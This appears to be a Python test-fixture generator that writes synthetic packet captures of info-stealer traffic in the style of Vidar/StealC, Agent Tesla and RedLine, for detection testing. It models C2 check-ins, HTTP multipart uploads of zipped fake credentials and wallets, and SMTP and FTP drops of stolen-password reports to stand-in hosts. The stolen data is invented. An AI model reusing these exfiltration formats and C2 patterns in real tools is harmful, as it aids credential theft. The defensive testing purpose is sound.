#!/usr/bin/env python3
"""Generate small synthetic captures of info-stealer traffic, for testing.

  samples/stealers/stealer_http_vidar_style.pcap   Vidar/StealC style: public-IP check, check-in with hwid/build, browser-decryption DLLs,
                                                   then a zip of Passwords.txt, Cookies, Autofill, wallets and information.txt uploaded
  samples/stealers/stealer_smtp_agenttesla.pcap    Agent Tesla style: an email with subject "PW_user/PC" and a stolen-password report
  samples/stealers/stealer_ftp_agenttesla.pcap     Agent Tesla style: FTP upload of PW_user-PC_<date>.html
  samples/stealers/stealer_redline_wcf.pcap        RedLine style: WCF net.tcp session with the Entity/Id contract to an internet server

The stolen "data" is invented and the payloads are not working malware. Addresses are private or from documentation ranges.
"""
import base64, io, os, random, zipfile
from gen_worm_pcaps import Cap, Tcp, background
import gen_worm_pcaps
from gen_malware_pcaps import dns, tls_session

gen_worm_pcaps.OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'samples', 'stealers')


def http(cap, c, s, t, req, resp=b'HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n\r\nok'):
    x = Tcp(cap, c, s, 80)
    t = x.say(x.open(t), True, req)
    t = x.say(t + .08, False, resp)
    return x.close(t + .02)


def fake_log():
    z = io.BytesIO()
    with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as f:
        f.writestr('information.txt', 'Version: 9.1\nDate: 03.12.2026 10:14\nMachineID: 6f1c0a2e\nUser name: jsmith\nComputer name: DESKTOP-4FQ2K\nOS: Windows 11 Pro x64\nIP: 192.0.2.44\n')
        f.writestr('Passwords.txt', ''.join('URL: https://site%d.example\nLogin: jsmith\nPassword: %s\n\n' % (i, 'x' * 10) for i in range(6)))
        f.writestr('Cookies/Google Chrome_Default.txt', '.example.test\tTRUE\t/\tFALSE\t0\tsid\tredacted\n' * 30)
        f.writestr('Autofill/Google Chrome_Default.txt', 'email: jsmith@example.test\n')
        f.writestr('Wallets/MetaMask/000003.log', os.urandom(0) + b'redacted' * 40)
        f.writestr('Telegram/tdata/key_datas', b'redacted' * 8)
        f.writestr('screenshot.jpg', b'\xff\xd8\xff\xe0' + b'\0' * 200)
    return z.getvalue()


def gen_vidar():
    cap = Cap('stealer_http_vidar_style.pcap', 8101)
    victim, dnsd, c2 = '10.60.0.31', '10.60.0.1', '198.51.100.140'
    background(cap, [victim, '10.60.0.40'], 60, dns=dnsd)
    dns(cap, 1.0, victim, dnsd, 'ip-api.com', '192.0.2.200')
    http(cap, victim, '192.0.2.200', 1.1, b'GET /json HTTP/1.1\r\nHost: ip-api.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n',
         b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 34\r\n\r\n{"query":"192.0.2.44","cc":"US"}  ')
    dns(cap, 3.0, victim, dnsd, 'panel-77.example.test', c2)
    b = '----' + 'a1b2c3d4e5'
    form = ''.join('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (b, k, v) for k, v in [('hwid', '6F1C0A2E7B9D'), ('build', 'cash77'), ('token', 'af31c09e')]) + '--%s--\r\n' % b
    req = ('POST /7c2a9e41b06d.php HTTP/1.1\r\nHost: panel-77.example.test\r\nContent-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\n\r\n' % (b, len(form))).encode() + form.encode()
    t = http(cap, victim, c2, 3.2, req)
    for i, dll in enumerate(['sqlite3', 'freebl3', 'mozglue', 'msvcp140', 'nss3', 'softokn3', 'vcruntime140']):
        body = b'MZ' + random.randbytes(1200)
        t = http(cap, victim, c2, t + .2, ('GET /9b3c1f/%s.dll HTTP/1.1\r\nHost: panel-77.example.test\r\n\r\n' % dll).encode(),
                 b'HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n' % len(body) + body)
    z = fake_log()
    head = ('--%s\r\nContent-Disposition: form-data; name="hwid"\r\n\r\n6F1C0A2E7B9D\r\n--%s\r\nContent-Disposition: form-data; name="file"; filename="6F1C0A2E7B9D.zip"\r\nContent-Type: application/zip\r\n\r\n' % (b, b)).encode()
    body = head + z + ('\r\n--%s--\r\n' % b).encode()
    req = ('POST /7c2a9e41b06d.php HTTP/1.1\r\nHost: panel-77.example.test\r\nContent-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\n\r\n' % (b, len(body))).encode() + body
    http(cap, victim, c2, t + 1.5, req)
    cap.save()


def gen_smtp():
    cap = Cap('stealer_smtp_agenttesla.pcap', 8102)
    victim, dnsd, mx = '10.61.0.12', '10.61.0.1', '203.0.113.25'
    background(cap, [victim], 40, dns=dnsd)
    dns(cap, 1.0, victim, dnsd, 'mail.example-host.test', mx)
    report = ('<html>Time: 12/03/2026 10:21:07<br>User Name: jsmith<br>Computer Name: DESKTOP-4FQ2K<br>OSFullName: Microsoft Windows 11 Pro<br>'
              'CPU: Intel(R) Core(TM) i5<br>RAM: 16247 MB<br>IP Address: 192.0.2.44<br><hr>'
              + ''.join('URL: https://site%d.example<br>Username: jsmith<br>Password: xxxxxxxx<br>Application: Chrome<br><hr>' % i for i in range(5)) + '</html>')
    b64 = base64.encodebytes(report.encode()).decode().replace('\n', '\r\n')
    msg = ('From: <sender@example-host.test>\r\nTo: <drop@example-host.test>\r\nSubject: PW_jsmith/DESKTOP-4FQ2K\r\nMIME-Version: 1.0\r\n'
           'Content-Type: multipart/mixed; boundary="--b0"\r\n\r\n----b0\r\nContent-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n\r\n'
           + b64 + '\r\n----b0--\r\n.\r\n')
    x = Tcp(cap, victim, mx, 587)
    t = x.open(1.2)
    for fromc, line in [(False, '220 mail.example-host.test ESMTP\r\n'), (True, 'EHLO DESKTOP-4FQ2K\r\n'), (False, '250-mail.example-host.test\r\n250 AUTH LOGIN PLAIN\r\n'),
                        (True, 'AUTH LOGIN\r\n'), (False, '334 VXNlcm5hbWU6\r\n'), (True, base64.b64encode(b'sender@example-host.test').decode() + '\r\n'), (False, '334 UGFzc3dvcmQ6\r\n'),
                        (True, base64.b64encode(b'redacted-pass').decode() + '\r\n'), (False, '235 Authentication succeeded\r\n'), (True, 'MAIL FROM:<sender@example-host.test>\r\n'),
                        (False, '250 OK\r\n'), (True, 'RCPT TO:<drop@example-host.test>\r\n'), (False, '250 Accepted\r\n'), (True, 'DATA\r\n'), (False, '354 Enter message\r\n'),
                        (True, msg), (False, '250 OK id=1\r\n'), (True, 'QUIT\r\n'), (False, '221 bye\r\n')]:
        t = x.say(t + .05, fromc, line.encode())
    x.close(t + .05)
    cap.save()


def gen_ftp():
    cap = Cap('stealer_ftp_agenttesla.pcap', 8103)
    victim, dnsd, ftp = '10.62.0.18', '10.62.0.1', '203.0.113.21'
    background(cap, [victim], 30, dns=dnsd)
    dns(cap, 1.0, victim, dnsd, 'ftp.example-host.test', ftp)
    x = Tcp(cap, victim, ftp, 21)
    t = x.open(1.2)
    name = 'PW_jsmith-DESKTOP-4FQ2K_2026_12_03_10_21_07.html'
    for fromc, line in [(False, '220 FTP ready\r\n'), (True, 'USER drop\r\n'), (False, '331 Password required\r\n'), (True, 'PASS redacted\r\n'), (False, '230 Logged in\r\n'),
                        (True, 'TYPE I\r\n'), (False, '200 OK\r\n'), (True, 'PASV\r\n'), (False, '227 Entering Passive Mode (203,0,113,21,195,80)\r\n'), (True, 'STOR %s\r\n' % name),
                        (False, '150 Opening data connection\r\n')]:
        t = x.say(t + .05, fromc, line.encode())
    d = Tcp(cap, victim, ftp, 50000)
    td = d.say(d.open(t + .02), True, b'<html>Time: 12/03/2026 10:21:07<br>User Name: jsmith<br>Computer Name: DESKTOP-4FQ2K<br>OSFullName: Microsoft Windows 11 Pro<br></html>')
    d.close(td + .02)
    t = x.say(td + .1, False, b'226 Transfer complete\r\n')
    x.close(t + .05)
    cap.save()


def gen_redline():
    cap = Cap('stealer_redline_wcf.pcap', 8104)
    victim, dnsd, c2 = '10.63.0.27', '10.63.0.1', '198.51.100.92'
    background(cap, [victim], 40, dns=dnsd)
    x = Tcp(cap, victim, c2, 15647)
    t = x.open(2.0)
    via = 'net.tcp://198.51.100.92:15647/'
    pre = b'\x00\x01\x00\x01\x02\x02' + bytes([len(via)]) + via.encode() + b'\x03\x08\x0c'
    t = x.say(t, True, pre)
    t = x.say(t + .05, False, b'\x0b')
    for k in range(4):
        t = x.say(t + .2, True, b'\x06' + b'\x80\x01' + b'V\x02\x0b\x01s\x04\x0b\x01a\x06V\x08D\n\x1e\x00\x82\xab\x0c' + ('http://tempuri.org/Entity/Id%d' % (k + 1)).encode() + random.randbytes(300))
        t = x.say(t + .1, False, b'\x06' + random.randbytes(900))
    t = x.say(t + .3, True, b'\x06' + b'http://tempuri.org/Entity/Id15' + random.randbytes(30000))
    x.close(t + .1)
    cap.save()


if __name__ == '__main__':
    random.seed(20261203)
    os.makedirs(gen_worm_pcaps.OUT, exist_ok=True)
    for g in (gen_vidar, gen_smtp, gen_ftp, gen_redline):
        g()
